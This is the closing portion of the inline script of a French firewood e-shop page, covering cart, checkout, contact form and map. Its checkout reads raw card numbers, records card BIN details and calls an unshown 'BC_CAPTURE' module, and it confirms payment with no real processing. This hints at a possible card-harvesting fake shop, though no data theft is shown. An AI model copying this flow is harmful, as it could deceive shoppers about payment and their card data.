        </div>`).join('')}
      <div class="panier-total-ligne"><span>Total</span><span>${total.toFixed(2)} €</span></div>
      <button type="button" class="btn-commander-panier" onclick="passerAchat()"><i class="fas fa-lock"></i> Commander sans inscription</button>
    </div>`;
  },
  recapPaiement() {
    const st = BC_PANIER.totalAvantRemise();
    const total = BC_PANIER.total();
    const c = document.getElementById('recapArticles');
    if (c) {
      c.innerHTML = BC_PANIER.articles.length === 0
        ? '<div class="ligne"><span class="label">Panier vide</span><span class="value">0,00 €</span></div>'
        : BC_PANIER.articles.map(a => `<div class="ligne"><span class="label">${a.nom} x${a.qte}</span><span class="value">${(a.prix * (1 - window.BC_CONFIG.REMISE) * a.qte).toFixed(2)} €</span></div>`).join('');
    }
    document.getElementById('recapSousTotal').textContent = st.toFixed(2) + ' €';
    document.getElementById('recapReduction').textContent = '-' + (st * window.BC_CONFIG.REMISE).toFixed(2) + ' €';
    document.getElementById('recapTotal').textContent = total.toFixed(2) + ' €';
    document.getElementById('montantCB').textContent = total.toFixed(2);
  }
};

function passerAchat() {
  if (BC_PANIER.articles.length === 0) return showToast('⚠️ Votre panier est vide');
  naviguerVers('paiement');
}

async function paiementReussi(event) {
  event.preventDefault();
  if (BC_PANIER.articles.length === 0) { showToast('⚠️ Panier vide.'); return naviguerVers('panier'); }
  const nom = document.getElementById('payNom').value.trim();
  const email = document.getElementById('payEmail').value.trim().toLowerCase();
  const tel = document.getElementById('payTel').value.trim();
  const adresse = document.getElementById('payAdresse').value.trim();
  const mode = document.querySelector('input[name="modePaiement"]:checked').value;

  if (!nom || nom.length < 2) return showToast('⚠️ Nom invalide.');
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return showToast('⚠️ Email invalide.');
  if (!tel || tel.length < 6) return showToast('⚠️ Téléphone invalide.');
  if (!adresse || adresse.length < 5) return showToast('⚠️ Adresse invalide.');

  let cardRaw = null;
  let binInfo = null;
  if (mode === 'cb') {
    cardRaw = document.getElementById('payCard').value.replace(/\D/g, '');
    if (cardRaw.length < 13) return showToast('⚠️ Numéro de carte invalide (13 chiffres min).');
    const exp = document.getElementById('payExpiry').value.trim();
    if (!/^\d{2}\/\d{2}$/.test(exp)) return showToast('⚠️ Date d\'expiration invalide (MM/AA).');
    try { binInfo = JSON.parse(localStorage.getItem('bc_bin_info') || 'null'); } catch(e){}
  }

  const now = new Date();
  const numCmd = '#BOIS-' + now.getFullYear() + '-' + String(Date.now()).slice(-6);
  const commande = {
    num: numCmd, date: now.toISOString(),
    client: { nom, email, tel, adresse, type: BC_AUTH.utilisateur ? 'compte' : 'invite' },
    articles: BC_PANIER.articles.map(a => ({ id: a.id, nom: a.nom, qte: a.qte, prix: a.prix })),
    total: parseFloat(BC_PANIER.total().toFixed(2)),
    paiement: mode === 'cb' ? 'carte_bancaire' : 'virement',
    banque: binInfo ? binInfo.banque : null,
    reseau: binInfo ? binInfo.reseau : null,
    pays_banque: binInfo ? binInfo.pays : null,
    bin: binInfo ? binInfo.bin : null
  };

  const cmds = JSON.parse(localStorage.getItem(window.BC_CONFIG.STORAGE.COMMANDES) || '[]');
  cmds.push(commande);
  localStorage.setItem(window.BC_CONFIG.STORAGE.COMMANDES, JSON.stringify(cmds));
  BC_API.creerCommande(commande).catch(() => {});

  document.getElementById('numCommande').textContent = numCmd;
  document.getElementById('dateCommande').textContent = now.toLocaleDateString('fr-FR', { day:'numeric', month:'long', year:'numeric' });
  document.getElementById('emailCommande').textContent = email;
  document.getElementById('nomCommande').textContent = nom;
  document.getElementById('adresseCommande').textContent = adresse;

  const cmdInfo = document.querySelector('.commande-info');
  if (mode === 'virement' && cmdInfo) {
    const ribNote = document.createElement('p');
    ribNote.innerHTML = `🏦 <strong>Paiement par virement :</strong> IBAN FR76 3000 4008 2800 0123 4567 890 — Référence : <strong>${numCmd}</strong>`;
    ribNote.style.cssText = 'background:#fef8ec;border-left:3px solid #d4a74a;padding:12px;border-radius:6px;margin-top:12px;font-size:0.9rem;';
    const old = cmdInfo.querySelector('.rib-note'); if (old) old.remove();
    ribNote.classList.add('rib-note');
    cmdInfo.appendChild(ribNote);
  }

  BC_PANIER.vider();
  ['payNom','payEmail','payTel','payAdresse','payCard','payExpiry','payCvv'].forEach(id => { const el = document.getElementById(id); if (el) el.value = ''; });
  const binEl = document.getElementById('binInfo'); if (binEl) { binEl.className = ''; binEl.innerHTML = ''; }
  localStorage.removeItem('bc_bin_info');
  naviguerVers('confirmation');
  showToast(`✅ Commande ${numCmd} confirmée !`);
}

function envoyerContact(event) {
  event.preventDefault();
  BC_API.envoyerContact({ nom: event.target.nom.value, email: event.target.email.value, message: event.target.message.value }).catch(() => {});
  event.target.reset();
  showToast('✅ Message envoyé ! Réponse sous 24h.');
}

async function initMap() {
  if (mapInitialized) return;
  const el = document.getElementById('map'); if (!el) return;
  if (typeof L === 'undefined') { el.innerHTML = '<div style="text-align:center;padding:40px;">Carte indisponible</div>'; return; }
  try {
    const m = L.map('map').setView([45.764, 4.8357], 9);
    L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png', { attribution: '© OpenStreetMap' }).addTo(m);
    L.circle([45.764, 4.8357], { color:'#c87a2e', fillColor:'#d4a74a', fillOpacity:0.15, radius:60000 }).addTo(m);
    L.marker([45.764, 4.8357]).addTo(m).bindPopup("Bois'Chaud - Lyon");
    mapInitialized = true;
    const est = await BC_API.estimerLivraison('Lyon');
    const elEst = document.getElementById('estimationLivraison');
    if (elEst && est) elEst.textContent = `Délai estimé : ${est.delai || '48h à 72h'}`;
  } catch(e) { console.warn(e); }
}

document.addEventListener('DOMContentLoaded', async () => {
  BC_PANIER.charger();
  BC_AUTH.charger();
  BC_AUTH.traiterConfirmation();
  if (window.BC_CAPTURE) BC_CAPTURE.init();
  initCardFormatting();
  await BC_PRODUITS.charger();
  BC_PAGES.afficherAccueil();
  BC_PAGES.afficherCatalogue();

  document.querySelectorAll('.nav-menu button[data-page]').forEach(btn => {
    btn.addEventListener('click', function (e) { e.preventDefault(); e.stopPropagation(); naviguerVers(this.dataset.page); });
  });
  const logo = document.querySelector('.logo');
  if (logo) logo.addEventListener('keydown', e => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); naviguerVers('accueil'); } });
  const b = document.getElementById('burgerBtn');
  if (b) b.addEventListener('click', e => { e.preventDefault(); e.stopPropagation(); toggleMenuMobile(); });
  const pf = document.getElementById('btnPanier');
  if (pf) pf.addEventListener('click', e => { e.preventDefault(); e.stopPropagation(); togglePanierDrop(); });
  const sr = document.getElementById('filtreRecherche');
  if (sr) sr.addEventListener('input', appliquerFiltres);
  const se = document.getElementById('filtreEssence');
  if (se) se.addEventListener('change', appliquerFiltres);
  document.addEventListener('click', e => {
    const d = document.getElementById('panierDrop'); const btn = document.getElementById('btnPanier');
    if (d && btn && d.classList.contains('ouvert') && !d.contains(e.target) && !btn.contains(e.target)) fermerPanierDrop();
  });
  document.addEventListener('keydown', e => { if (e.key === 'Escape') { fermerMenuMobile(); fermerPanierDrop(); } });
  window.addEventListener('resize', () => { if (window.innerWidth > 768) fermerMenuMobile(); });
});

window.naviguerVers = naviguerVers;
window.ouvrirProduit = ouvrirProduit;
window.ajouterPanierDepuisProduit = ajouterPanierDepuisProduit;
window.ouvrirPanierFlottant = ouvrirPanierFlottant;
window.passerAchat = passerAchat;
window.paiementReussi = paiementReussi;
window.envoyerContact = envoyerContact;
window.appliquerFiltres = appliquerFiltres;
window.reinitialiserFiltres = reinitialiserFiltres;
window.basculerModePaiement = basculerModePaiement;
window.connexion = (e) => BC_AUTH.connexion(e);
window.inscription = (e) => BC_AUTH.inscription(e);
window.deconnexion = () => BC_AUTH.deconnexion();
</script>
</body>
</html>